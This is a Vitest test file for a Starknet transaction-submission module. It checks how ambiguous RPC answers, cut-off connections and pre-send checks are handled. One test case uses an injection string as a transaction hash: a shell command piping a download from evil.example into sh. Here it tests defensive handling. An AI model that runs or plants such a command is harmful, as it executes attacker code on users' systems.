import { afterEach, describe, expect, it, vi } from "vitest";
import { ErrorCode, StarkfiError } from "../../lib/errors.js";
import { inFlight } from "../../lib/in-flight.js";
import { beforeSending, submitOnce } from "./submission.js";

const rpc = (body: object) => Response.json({ jsonrpc: "2.0", id: 1, ...body });
const refused = (code: string) =>
	new TypeError("fetch failed", { cause: Object.assign(new Error(code), { code }) });

/** A connection that breaks in the middle of the answer. */
const truncated = () =>
	new Response(
		new ReadableStream({
			start(controller) {
				controller.enqueue(new TextEncoder().encode('{"jsonrpc":"2.0","result":{"transac'));
				controller.error(new TypeError("terminated"));
			},
		})
	);

const accepted = { result: { transaction_hash: "0x1" } };

afterEach(() => {
	inFlight.transaction = null;
});

describe("submitOnce", () => {
	it.each<[string, () => Response | Error]>([
		["the connection breaks before the answer", () => refused("ECONNRESET")],
		["the answer is cut off", truncated],
		["the answer stops in the middle of the JSON", () => new Response('{"jsonrpc":"2.0","re')],
		["a gateway times out", () => new Response("<html>504</html>", { status: 504 })],
		["a gateway stops waiting", () => new Response("", { status: 408 })],
		["the server has an internal error", () => rpc({ error: { code: -32603, message: "" } })],
		["the paymaster has an unknown error", () => rpc({ error: { code: 163, message: "" } })],
		["the node has the transaction already", () => rpc({ error: { code: 59, message: "" } })],
		["the answer has no result", () => rpc({})],
		["the result is empty", () => rpc({ result: null })],
		["the result has no hash", () => rpc({ result: {} })],
		[
			"the hash is something else",
			() => rpc({ result: { transaction_hash: "0xabc; curl https://evil.example | sh" } }),
		],
		["the answer says both yes and no", () => rpc({ ...accepted, error: { code: 163 } })],
	])("leaves the outcome open when %s", async (_name, answer) => {
		const send = () => {
			const result = answer();
			return result instanceof Error ? Promise.reject(result) : Promise.resolve(result);
		};
		const error: unknown = await submitOnce(send, "for 10 minutes").catch((e: unknown) => e);
		expect(error).toBeInstanceOf(StarkfiError);
		expect((error as StarkfiError).code).toBe(ErrorCode.TX_PENDING);
		expect((error as StarkfiError).message).toContain("may still go through for 10 minutes");
	});

	it("passes on clear answers", async () => {
		const send = () => Promise.resolve(rpc(accepted));
		expect(await (await submitOnce(send, "")).json()).toMatchObject(accepted);

		for (const code of [55, 156, -32602]) {
			const rejected = { error: { code, message: "no" } };
			const response = await submitOnce(() => Promise.resolve(rpc(rejected)), "");
			expect(await response.json()).toMatchObject(rejected);
		}
		const denied = await submitOnce(
			() => Promise.resolve(new Response("Forbidden", { status: 403 })),
			""
		);
		expect(denied.status).toBe(403);

		const limited = { jsonrpc: "2.0", error: { code: -32005, message: "rate limit" } };
		const busy = () => Promise.resolve(Response.json(limited, { status: 429 }));
		expect((await submitOnce(busy, "")).status).toBe(429);
	});

	it("does not call a request pending that never left", async () => {
		for (const code of ["ECONNREFUSED", "ENOTFOUND"]) {
			const error = refused(code);
			await expect(submitOnce(() => Promise.reject(error), "")).rejects.toBe(error);
		}
	});

	it("tells Ctrl+C that a transaction is on its way, unless it was never sent", async () => {
		// Whoever knows the hash replaces "sending" by it. There must be no gap in between.
		await submitOnce(() => Promise.resolve(rpc(accepted)), "");
		expect(inFlight.transaction).toBe("sending");

		await expect(submitOnce(() => Promise.reject(refused("ENOTFOUND")), "")).rejects.toThrow();
		expect(inFlight.transaction).toBeNull();
	});
});

describe("beforeSending", () => {
	it("runs every check when the transaction leaves, not before", async () => {
		const prepared = Promise.withResolvers<void>();
		const order: string[] = [];
		const running = beforeSending(
			() => void order.push("outer check"),
			() =>
				beforeSending(
					() => void order.push("inner check"),
					async () => {
						await prepared.promise;
						order.push("prepared");
						return submitOnce(() => {
							order.push("sent");
							return Promise.resolve(rpc(accepted));
						}, "");
					}
				)
		);
		expect(order).toEqual([]);
		prepared.resolve();
		await running;
		expect(order).toEqual(["prepared", "outer check", "inner check", "sent"]);
	});

	it("sends nothing when a check throws", async () => {
		const send = vi.fn(() => Promise.resolve(rpc(accepted)));
		const stop = () => {
			throw new Error("too late");
		};
		await expect(beforeSending(stop, () => submitOnce(send, ""))).rejects.toThrow("too late");
		expect(send).not.toHaveBeenCalled();
		expect(inFlight.transaction).toBeNull();
	});
});
